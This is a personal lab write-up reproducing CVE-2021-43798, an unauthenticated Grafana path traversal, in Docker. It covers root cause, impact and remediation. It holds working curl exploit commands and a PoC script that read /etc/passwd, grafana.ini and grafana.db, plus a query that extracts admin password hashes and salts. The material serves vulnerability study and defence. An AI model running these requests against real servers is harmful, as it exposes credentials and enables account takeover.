---
title: "CVE-2021-43798 Reproduction - Grafana Path Traversal"
summary: "Reproduced a Grafana path traversal that reads arbitrary files with a single unauthenticated HTTP request, in a Docker lab, with the root-cause code and remediation"
type: personal
role: "Solo"
period: "2026.07"
tags: ["Vulnerability Analysis", "CVE", "Path Traversal", "Docker", "Grafana"]
cat: re
order: 4
list_title: "CVE-2021-43798 reproduction (Grafana path traversal)"
kind: "report"
finding: "Reproduced reading /etc/passwd, config files and the SQLite DB with one unauthenticated GET request, in a Docker lab"
key_num: "7.5"
key_label: "CVSS 3.1"
---

| Item | Detail |
|---|---|
| CVE | CVE-2021-43798 (CVSS 3.1: 7.5, `AV:N/AC:L/PR:N/UI:N/C:H`) |
| Affected | Grafana 8.0.0-beta1 ~ 8.3.0 |
| Type | Unauthenticated path traversal (arbitrary file read) |
| Environment | Docker (`grafana/grafana:8.3.0`), cross-checked on macOS (Apple Silicon) and an Ubuntu ARM64 VM |

## 1. Summary
Grafana bundles data-source plugins (mysql, prometheus, etc.) and serves their static assets under `/public/plugins/<plug-id>/`. The flaw is that the path after `<plug-id>` is **passed straight into Go's `filepath.Join()` without validation**, so `../` sequences are processed as-is. An attacker can repeat `../` to escape the plugin directory and read arbitrary files.

- This is a **code defect, not a misconfiguration**. A 2021-04 refactor of `pkg/api/plugins.go` dropped the path-normalization check.
- No authentication is required; a single remote HTTP GET is enough.

## 2. Environment
It triggers on a default install with no config changes.

```yaml
# docker-compose.yml
services:
  grafana:
    image: grafana/grafana:8.3.0
    container_name: cve-2021-43798-grafana
    ports:
      - "3000:3000"
```

```bash
docker compose up -d
docker ps
```

![Figure 1. Docker environment](/assets/img/grafana/env.png)
*Figure 1. grafana:8.3.0 container running*

## 3. Reproduction

### 3-1. Reading /etc/passwd
`--path-as-is` tells curl to send `../` to the server without normalizing it first.

```bash
curl --path-as-is -s "http://localhost:3000/public/plugins/mysql/../../../../../../../../etc/passwd"
```

![Figure 2. /etc/passwd leaked](/assets/img/grafana/passwd.png)
*Figure 2. Escaping the plugin path exposes the full user list from /etc/passwd*

### 3-2. Reading the Grafana config
The same technique reads the entire `grafana.ini`.

```bash
curl --path-as-is -s "http://localhost:3000/public/plugins/mysql/../../../../../../../../etc/grafana/grafana.ini"
```

![Figure 3. grafana.ini leaked](/assets/img/grafana/ini.png)
*Figure 3. Config file exposed*

### 3-3. Stealing the SQLite DB
Even Grafana's SQLite DB can be read.

```bash
curl --path-as-is -s "http://localhost:3000/public/plugins/mysql/../../../../../../../../var/lib/grafana/grafana.db" -o grafana.db
file grafana.db   # SQLite 3.x database
sqlite3 grafana.db "SELECT login, email, password, salt FROM user;"
```

The query exposes the `admin` account's **password hash and salt**, which can lead to admin takeover. The hash is omitted on this public page.

## 4. PoC script
A small wrapper to test different file paths.

```bash
#!/bin/bash
# poc.sh - CVE-2021-43798 Grafana Path Traversal PoC
TARGET="http://localhost:3000"
FILE="${1:-/etc/passwd}"
curl --path-as-is -s "${TARGET}/public/plugins/mysql/../../../..${FILE}"
```

```bash
./poc.sh /etc/passwd
./poc.sh /etc/grafana/grafana.ini
```

Implemented on macOS (Apple Silicon), then cloned to an Ubuntu ARM64 VM and re-run with the same result.

## 5. Impact

| File read | Exposed |
|---|---|
| `/etc/passwd` | Full user list |
| `/etc/grafana/grafana.ini` | Entire config |
| `/var/lib/grafana/grafana.db` | DB theft, admin password hash and salt |

A single arbitrary-file-read leads through config and DB exposure to **possible admin account takeover**.

## 6. Remediation

1. **Upgrade to Grafana 8.3.1 or later** (adds path-normalization validation)
2. Do not expose Grafana directly to the internet; restrict it to VPN/internal networks
3. For exposed instances, immediately rotate the admin password and API keys

## Takeaways

- **Root cause of path traversal**: when user input goes into a file path without normalizing and validating `../`, the framework's path-join function (`filepath.Join`) happily walks up directories.
- **Reach of a read-only flaw**: it does not stop at "reading one file"; through config and DB it can reach account takeover.
- **Cross-environment check**: identical results on macOS and Ubuntu ARM64 support that it is a code defect, not environment-specific.
